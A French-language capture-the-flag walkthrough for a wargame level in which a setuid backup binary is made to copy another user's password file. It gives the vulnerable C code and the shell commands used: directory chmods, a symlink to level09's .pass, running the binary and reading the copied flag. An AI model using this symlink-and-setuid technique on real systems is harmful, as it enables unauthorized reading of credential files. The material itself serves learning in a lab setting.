# Level08 - Symlink Exploitation Walkthrough

## Overview
Le binaire `level08` ouvre un fichier en lecture et le copie dans `./backups/`. Setuid level09 = peut lire les fichiers de level09. Exploitation via symlink vers `level09/.pass`.

---

## Code clé

```c
strncpy(dest_path, BACKUP_DIR, BACKUP_DIR_LEN + 1);  // "./backups/"
strncat(dest_path, argv[1], ...);                     // concatène avec param

FILE *src_file = fopen(argv[1], "r");                // lit ton fichier
dest_fd = open(dest_path, O_WRONLY | O_CREAT | O_TRUNC, 0664);
write(dest_fd, ...);                                  // écrit dans backups/
```

**Point critique** : Le path final = `./backups/<ton_argument>`

---

## Exploitation

### Étape 1a : Permissions pour créer le symlink
```bash
chmod 760 .
```
- **User** (level08) : rw- → peut créer/modifier le symlink
- **Group** : r-- → lecture seule (pas encore besoin d'écrire)

### Étape 1b : Créer le symlink
```bash
ln -s /home/users/level09/.pass lien_symlink
```
Symlink appartient à level08 et pointe vers level09/.pass.

### Étape 1c : Permissions pour que le binaire écrive dans backups/
```bash
chmod 770 .
```
- **Group** : rwx → **binaire (setuid level09, dans le group) peut créer `./backups/`**

### Étape 2 : Exécuter le binaire
```bash
./level08 lien_symlink
```

| Sous-étape | Résultat |
|-----------|----------|
| `fopen("lien_symlink", "r")` | Binaire (setuid level09) lit `/home/users/level09/.pass` ✓ |
| `dest_path = "./backups/lien_symlink"` | Chemin construit correctement |
| `open(dest_path, 0664)` | Crée le fichier dans backups/ (group a rwx) |
| `write()` | Écrit le contenu du `.pass` dedans |
| **ACL backups/** | Permet à level08 de lire le fichier créé ✓ |

### Étape 3 : Lire le flag
```bash
cat ./backups/lien_symlink
```

---

## Pourquoi ça marche

1. **Symlink resolving** : `fopen()` suit le symlink → accède au vrai `.pass`
2. **Setuid** : Binaire exécuté comme level09 → droits de lecture sur level09/.pass
3. **Path construction** : `strncat` crée `./backups/lien_symlink` (valide)
4. **ACL magic** : `backups/` a ACLs qui donnent droits lect à level08 sur les fichiers créés dedans